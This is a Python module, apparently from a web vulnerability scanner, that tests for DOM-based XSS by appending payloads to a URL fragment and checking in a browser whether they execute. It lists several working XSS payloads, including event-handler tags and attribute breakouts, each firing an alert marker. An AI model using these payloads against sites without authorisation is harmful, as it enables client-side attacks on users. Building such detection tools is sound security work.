"""Dynamic DOM-XSS verification.

Loads the page with a payload placed in the URL fragment (`#...`) - which is never
sent to the server, so any execution is a genuine client-side DOM XSS - and uses the
browser verifier to confirm a real execution event. This both confirms static
candidates and finds hash-driven DOM XSS that leaves no server-side trace.

Payloads are slash-separated (`<img/src=x/onerror=...>`) so they survive the browser's
fragment encoding, which turns spaces into %20 and would otherwise break the tag.
"""
from __future__ import annotations

from dataclasses import dataclass

FRAGMENT_PAYLOADS = (
    "<img/src=x/onerror=alert({m})>",
    "<svg/onload=alert({m})>",
    # document.write/writeln sinks DO execute an injected <script> (innerHTML sinks
    # don't - there it simply won't fire, so this adds coverage without false hits).
    # No spaces, so it survives the browser's fragment encoding intact.
    "<script>alert({m})</script>",
    "<iframe/onload=alert({m})>",
    "<details/open/ontoggle=alert({m})>",
    # attribute breakout: when the hash is inserted INTO a quoted attribute value
    # (e.g. <img src='.../cloud{hash}.jpg'>), a full tag won't fire - close the
    # quote and add an event handler instead. Slash separators dodge %20 encoding;
    # a later quote in the template closes the handler (xss-game level3 shape).
    "'/onerror='alert({m})",
    '"/onerror="alert({m})',
    "' onerror='alert({m})",
    "javascript:alert({m})",
)


@dataclass
class DomHit:
    payload: str
    poc_url: str
    sink: str


def verify_fragment(verifier, url: str, mark: str,
                    payloads=FRAGMENT_PAYLOADS) -> DomHit | None:
    """Return a DomHit if any fragment payload executes in the browser, else None."""
    base = url.split("#", 1)[0]
    for template in payloads:
        payload = template.format(m=mark)
        poc = f"{base}#{payload}"
        try:
            result = verifier.verify(poc, mark)
        except Exception:
            return None
        if getattr(result, "executed", False):
            return DomHit(payload=payload, poc_url=poc, sink=result.sink)
    return None
